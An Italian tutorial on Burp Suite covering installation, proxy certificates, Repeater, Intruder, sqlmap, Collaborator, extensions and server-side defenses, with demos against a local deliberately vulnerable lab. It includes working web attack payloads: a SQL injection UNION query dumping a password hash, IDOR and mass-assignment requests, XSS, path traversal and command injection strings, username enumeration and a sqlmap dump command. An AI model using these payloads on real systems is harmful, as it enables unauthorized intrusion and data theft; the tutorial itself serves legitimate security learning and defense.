---
title: "Burp Suite: cos'è, download e come usarlo (guida pratica)"
slug: burp-suite
description: "Burp Suite spiegato bene: cos'è, se è gratis, download, certificato e prima richiesta. Poi Repeater, Intruder, payload provati, estensioni e difese."
image: /burp-suite-web-application-penetration-testing.webp
draft: false
date: 2026-02-05T00:00:00.000Z
categories:
  - web-hacking
subcategories:
  - recon
tags:
  - burp suite
  - web fuzzing
  - web hacking
  - Web Application Security
  - Web Penetration Testing
featured: true
lastmod: 2027-01-01T00:00:00.000Z
---
**Burp Suite è il programma che ti fa vedere e cambiare quello che il browser manda a un sito.** È lo strumento base di chi cerca falle nelle applicazioni web. Qui lo installi, fermi la prima richiesta e impari a trovare SQL injection, IDOR e altri errori con richieste provate.

## Cos'è Burp Suite e a cosa serve

Burp Suite è un programma per controllare la sicurezza di siti, applicazioni web e API. Si mette **in mezzo fra il browser e il sito**: vedi ogni richiesta, la fermi, la cambi e guardi come risponde il server. Questo tipo di programma si chiama **proxy**. Lo sviluppa PortSwigger.

![Burp Suite sta fra il browser e il sito](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtCcm93c2VyIHwgQnVycCBTdWl0ZSB8IFNpdG8mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUHJlenpvOiAxMDAmcXVvdDssICZxdW90OzIgJmd0OyAzIHwgUHJlenpvIGNhbWJpYXRvOiAxJnF1b3Q7LCAmcXVvdDszICZndDsgMiB8IFJpc3Bvc3RhIGRlbCBzZXJ2ZXImcXVvdDssICZxdW90OzIgJmd0OyAxIHwgUmlzcG9zdGEgZGEgbGVnZ2VyZSBvIGNhbWJpYXJlJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjQxNiIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iNzUiIHgyPSIxMDEuMzMzIiB5Mj0iNDA0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9Ijc1IiB4Mj0iMjgwIiB5Mj0iNDA0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI3NSIgeDI9IjQ1OC42NjciIHkyPSI0MDQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSIxMTEuNjQyIiB5PSI4OSIgd2lkdGg9IjE1OC4wNSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIxMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjEuIFByZXp6bzogMTAwPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTM4IiB4Mj0iMjc2IiB5Mj0iMTM4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNTcuMTgxIiB5PSIxNjIiIHdpZHRoPSIyMjQuMzA0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gUHJlenpvIGNhbWJpYXRvOiAxPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyMTEiIHgyPSI0NTQuNjY3IiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNTQuNjc4IiB5PSIyMzUiIHdpZHRoPSIyMjkuMzEyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjI1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gUmlzcG9zdGEgZGVsIHNlcnZlcjwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjI4NCIgeDI9IjI4NCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNjcuNzI5MSIgeT0iMzA4IiB3aWR0aD0iMjQ1Ljg3NSIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIFJpc3Bvc3RhIGRhIGxlZ2dlcmUgbzwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIzNTMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmNhbWJpYXJlPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIzODAiIHgyPSIxMDUuMzMzIiB5Mj0iMzgwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxMDEuMzMzIiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5Ccm93c2VyPC90ZXh0PgogIDxyZWN0IHg9IjE5OC42NjciIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5CdXJwIFN1aXRlPC90ZXh0PgogIDxyZWN0IHg9IjM3Ny4zMzMiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDU4LjY2NyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+U2l0bzwvdGV4dD4KPC9zdmc+Cg==)

Serve perché un sito si fida spesso di quello che arriva dal browser. Un campo bloccato nella pagina non è bloccato nella richiesta: con Burp lo cambi e scopri se il server controlla davvero.

| Strumento | Che cosa fa |
| --- | --- |
| **Proxy** | Ferma, mostra e registra le richieste |
| **Repeater** | Rimanda una richiesta cambiata a mano |
| **Intruder** | Prova in automatico una lista di valori |
| **Decoder** | Traduce Base64, URL e altri formati |
| **Comparer** | Mostra le differenze fra due risposte |
| **Sequencer** | Controlla se i token sono prevedibili |
| **Scanner** | Cerca vulnerabilità da solo, nella versione a pagamento |

## Burp Suite è gratis? Community e Professional

Sì, la **Community Edition** è gratuita e basta per imparare e per fare test a mano. La **Professional** costa 499 dollari, prezzo letto sul sito ufficiale il 1° gennaio 2027. L'abbonamento è personale e c'è una prova gratuita.

| Funzione | Community | Professional |
| --- | --- | --- |
| Proxy, Repeater, Decoder, Comparer | Sì | Sì |
| Intruder | Versione dimostrativa | Completo |
| Salvare il progetto | No | Sì |
| Scanner automatico | No | Sì |
| Collaborator per le falle cieche | No | Sì |
| Ricerca in tutto il progetto | No | Sì |
| Estensioni | Quasi tutte | Tutte |

Scegli la Professional se lavori per clienti: salvare il progetto e usare Collaborator fa risparmiare ore. Esiste anche **Burp Suite DAST**, pensata per le aziende che controllano molti siti in automatico.

### Burp Suite Professional license key e crack

La chiave di licenza arriva con l'abbonamento o con la prova gratuita. Le versioni «crack» su GitHub e forum sono un pessimo affare: dentro Burp passano password, cookie e dati dei clienti, e un programma modificato può copiarli.

## Burp Suite download e installazione

Scaricalo da **portswigger.net**. Servono un sistema a 64 bit e almeno 4 GB di RAM, meglio 16 per i progetti grandi.

| Sistema | Che cosa fare |
| --- | --- |
| Windows | Scarica l'installer, aprilo e segui i passaggi |
| Mac | Scegli Intel o Apple Silicon. Il file JAR su Apple Silicon non va |
| Linux | Scarica l'installer per la tua macchina, Intel o ARM |
| Kali Linux | Installa il pacchetto `burpsuite` |

Su Kali:

```bash
sudo apt update
sudo apt install burpsuite
burpsuite
```

Al primo avvio scegli un progetto temporaneo, lascia le impostazioni proposte e premi **Start Burp**.

## Come usare Burp Suite: la prima richiesta

Per iniziare non devi configurare niente: Burp ha un **browser già pronto**.

1. Apri **Proxy → Intercept** e premi **Open Browser**.
2. Vai su un sito di prova che hai il permesso di controllare.
3. Attiva **Intercept on** e ricarica la pagina: la richiesta si ferma in Burp.
4. Cambia un valore e premi **Forward** per mandarla, oppure **Drop** per buttarla.
5. Torna su **Intercept off** e naviga normalmente.

Di solito lavorerai con l'intercettazione spenta. Tutto resta comunque in **Proxy → HTTP history**: usa ogni funzione del sito come un utente qualsiasi, poi rileggi le richieste con calma.

### Imposta lo scope prima di provare

Lo **scope** è l'elenco dei siti che puoi testare. Fai clic destro su una richiesta e scegli **Add to scope**, poi filtra la cronologia per vedere solo quelli. Così non mandi per sbaglio un attacco a un servizio esterno, come quello dei pagamenti.

## Certificato Burp Suite per Firefox e Android

Con il browser di Burp salta questo passo. Serve solo se usi un altro browser o un telefono: senza il certificato di Burp, i siti HTTPS danno errore.

**Firefox:**

1. Nelle impostazioni di rete metti il proxy `127.0.0.1:8080`, anche per HTTPS.
2. Con Burp aperto vai su `http://burpsuite` e scarica **CA Certificate**.
3. Cerca **Certificates** nelle impostazioni, apri **View Certificates → Authorities** e premi **Import**.
4. Spunta la fiducia per i siti web e riavvia Firefox.

**Android:** in Burp crea un listener raggiungibile dalla rete, poi nel Wi-Fi del telefono imposta come proxy l'IP del PC. Esporta il certificato in formato DER, con estensione `.der`, e installalo. Da **Android 7** in poi molte app non accettano i certificati aggiunti dall'utente e alcuni passaggi chiedono un telefono di prova con i permessi di root.

> Usa un profilo del browser separato e togli il certificato quando hai finito. Chi avesse la chiave privata del tuo Burp potrebbe leggere il tuo traffico.

## Repeater: trovare le falle a mano

Repeater è lo strumento che userai di più. Dalla cronologia premi **Ctrl+R**, cambia una sola cosa, premi **Send** e confronta la risposta. Gli esempi vengono da un'applicazione di prova locale, vulnerabile apposta.

### SQL injection

Un apice dopo il numero rompe la query, cioè la domanda che il sito fa al database:

```http
GET /product?id=1' HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 500 Internal Server Error

OperationalError: unrecognized token: "'"
```

L'errore dice che il testo arriva al database senza controllo. Con `1 ORDER BY 4--` arriva un altro errore, quindi le colonne sono tre. A quel punto si chiedono i dati di un'altra tabella:

```http
GET /product?id=0%20UNION%20SELECT%20NULL,username,password%20FROM%20users-- HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 200 OK

admin: 5f4dcc3b5aa765d61d8327deb882cf99
```

È tornato l'utente admin con l'hash della password. In un test vero fermati appena hai la prova: non serve scaricare tutti gli utenti.

### IDOR: vedere i dati di un altro

Alice ha l'ordine 101. Cambia il numero in 102 e tieni la sua sessione:

```http
GET /api/orders/102 HTTP/1.1
Host: 127.0.0.1:8099
```

```text
{"id": 102, "owner": "bob", "total": 9}
```

Il server ha mostrato l'ordine di Bob. Questa falla si chiama **IDOR**: il sito controlla chi sei, ma non se quell'oggetto è tuo. Prova sempre con due account tuoi.

### Mass assignment: diventare admin con un campo in più

La pagina permette di cambiare solo il nome. Aggiungi a mano il campo del ruolo:

```http
POST /api/me HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/json

{"name":"alice","role":"admin"}
```

```text
{"name": "alice", "role": "admin"}
```

Il server ha salvato tutto quello che ha ricevuto. Per trovare i nomi dei campi guarda le altre risposte dell'API: spesso li mostrano già.

### Altri payload da provare in Repeater

| Falla | Che cosa mandare | Segnale |
| --- | --- | --- |
| [XSS](/articoli/xss/) | `<img src=x onerror=alert(1)>` | Torna uguale nella pagina e il browser lo esegue |
| [Path traversal](/articoli/path-traversal/) | `../../../../etc/hostname` | Vedi il contenuto del file |
| [Command injection](/articoli/command-injection/) | `127.0.0.1;id` | Compare l'utente del server |
| [CSRF](/articoli/csrf/) | La stessa richiesta senza token | Viene accettata lo stesso |
| Controllo degli accessi | La stessa richiesta senza cookie | Ricevi i dati comunque |

Nell'indirizzo ricorda di codificare spazi e simboli: seleziona il testo e premi **Ctrl+U**.

## Intruder: provare una lista di valori

Intruder ripete la stessa richiesta cambiando un punto, segnato con `§`. Mandagli la richiesta con **Ctrl+I**.

| Tipo di attacco | Come lavora | Quando usarlo |
| --- | --- | --- |
| **Sniper** | Una lista, un punto alla volta | Cercare ID, file, parametri |
| **Battering ram** | Lo stesso valore in tutti i punti | Nome utente ripetuto due volte |
| **Pitchfork** | Più liste che avanzano insieme | Coppie già note di utente e password |
| **Cluster bomb** | Tutte le combinazioni | Poche voci per lista, altrimenti esplode |

Esempio: scoprire quali utenti esistono. Il punto da cambiare è il nome:

```http
POST /login HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/x-www-form-urlencoded

username=§admin§&password=x
```

Nel laboratorio un utente vero risponde `Wrong password`, uno inventato `User not found`. Attenzione: qui stato e lunghezza sono **identici**, 200 e 14. Chi ordina solo per lunghezza non vede niente, quindi usa **Grep - Match** sul testo dell'errore.

Nella Community Intruder è rallentato. Per liste lunghe usa [ffuf](/articoli/ffuf/). E prima di provare password controlla il blocco degli account: pochi tentativi possono chiudere fuori gli utenti veri.

## Burp Suite e sqlmap insieme

Quando Repeater ti dà un sospetto, salva la richiesta in un file con **Copy to file** e passala a [sqlmap](/articoli/sqlmap/). Porta con sé cookie e intestazioni:

```bash
sqlmap -r request.txt -p id --batch --dump -T users
```

Nel laboratorio ha estratto la tabella `users`, ma ha anche provocato 39 errori sul server. Su un sito di produzione chiedi prima e limita il test al parametro sospetto.

## Collaborator: le falle che non rispondono

A volte il server esegue il tuo payload ma non mostra niente. **Collaborator**, solo nella Professional, ti dà un indirizzo unico. Lo inserisci nella richiesta con **Insert Collaborator payload**: se il server lo contatta, hai la prova.

È utile per SSRF (il server visita un indirizzo scelto da te), XXE e command injection cieca. Un semplice contatto DNS però non basta: può venire da un antivirus o da un filtro. Guarda chi ha chiamato e con quale protocollo.

## Estensioni Burp Suite da installare

Si trovano in **Extensions → BApp Store**. Queste funzionano anche nella Community:

| Estensione | A che cosa serve |
| --- | --- |
| **Autorize** | Ripete ogni richiesta con un utente meno potente |
| **Param Miner** | Cerca parametri nascosti |
| **JWT Editor** | Legge e modifica i token JWT |
| **Turbo Intruder** | Manda moltissime richieste, utile per le race condition |
| **Logger++** | Registra e filtra le richieste di tutti gli strumenti |

Parti da Autorize: gli errori nei permessi sono frequenti e nessuno scanner li capisce bene.

## Lo scanner di Burp Suite Professional

Da **Dashboard → New scan** inserisci l'indirizzo e scegli una modalità. **Lightweight** dura al massimo 15 minuti ed è un buon inizio. Lo scanner manda dati veri nei moduli: può creare ordini, inviare email o cancellare contenuti. Escludi queste pagine e controlla a mano ogni risultato.

## Come difendersi da questi attacchi

Bloccare Burp non serve: cambia solo lo strumento. Conta quello che fa il server.

- **Controlla tutto sul server**: prezzo, ruolo e proprietario non si leggono mai dal browser.
- **Usa query con parametri** contro la SQL injection, e mostra agli utenti errori generici.
- **Accetta solo i campi previsti**: un campo in più va rifiutato.
- **Dai la stessa risposta** per utente inesistente e password sbagliata.
- **Limita i tentativi** di accesso e attiva la verifica in due passaggi.

Nei log cerca molti errori 500 dallo stesso indirizzo, numeri di ordine richiesti in fila e apici o tag HTML nei parametri. Il nome del programma invece si falsifica facilmente.

## Problemi comuni con Burp Suite

| Problema | Causa | Soluzione |
| --- | --- | --- |
| Il sito non si carica | L'intercettazione è attiva | Premi Forward o spegnila |
| Errore di certificato | Manca il certificato di Burp | Importalo fra le autorità |
| Nessuna richiesta nella cronologia | Il browser non usa il proxy | Controlla indirizzo e porta, o usa quello di Burp |
| Porta 8080 occupata | La usa un altro programma | Cambia porta nelle impostazioni del Proxy |
| Un'app del telefono non funziona | Accetta solo il suo certificato | Usa una versione di prova dell'app o un dispositivo di laboratorio |
| Burp è lento | Poca memoria o troppo traffico | Imposta lo scope e chiudi le schede inutili |

## Burp Suite o OWASP ZAP: le alternative

| Programma | Sceglilo se |
| --- | --- |
| Burp Suite Community | Vuoi imparare i test a mano, con molte guide disponibili |
| Burp Suite Professional | Fai test per lavoro |
| ZAP | Vuoi uno scanner gratuito e open source |
| Caido | Cerchi un proxy più recente e leggero |

Per chi comincia il consiglio è Burp Community: laboratori e guide usano quasi sempre quello. ZAP è la scelta giusta quando serve uno scanner senza spendere.

## Imparare Burp Suite: Academy e certificazione

La **[Web Security Academy](https://portswigger.net/web-security)** di PortSwigger è gratuita, con laboratori pratici nel browser. Inizia da SQL injection, controllo degli accessi e XSS: bastano Proxy e Repeater.

La certificazione si chiama **Burp Suite Certified Practitioner (BSCP)**. Vale cinque anni e per l'esame serve un abbonamento Professional attivo.

## Domande frequenti

**Usare Burp Suite è legale?** Sì. È illegale usarlo su siti altrui senza permesso scritto. Per esercitarti scegli i laboratori gratuiti.

**Burp Suite è uno scanner di vulnerabilità?** Anche, ma solo nella Professional. Nella Community trovi le falle a mano.

**Burp Suite si usa ancora?** Sì, è uno degli strumenti più usati nei test sulle applicazioni web ed è aggiornato spesso.

**Quali sono i limiti di Burp Suite?** La Community non salva i progetti, la Professional costa, e nessuna delle due capisce da sola la logica del tuo sito.

**Burp Suite funziona online?** No, è un programma da installare sul computer.

## Fonti

- [PortSwigger: edizioni e prezzo di Burp Suite](https://portswigger.net/burp/pro)
- [PortSwigger Docs: installare Burp Suite](https://portswigger.net/burp/documentation/desktop/getting-started/system-requirements)
- [PortSwigger Docs: certificato del proxy](https://portswigger.net/burp/documentation/desktop/external-browser-config/certificate)
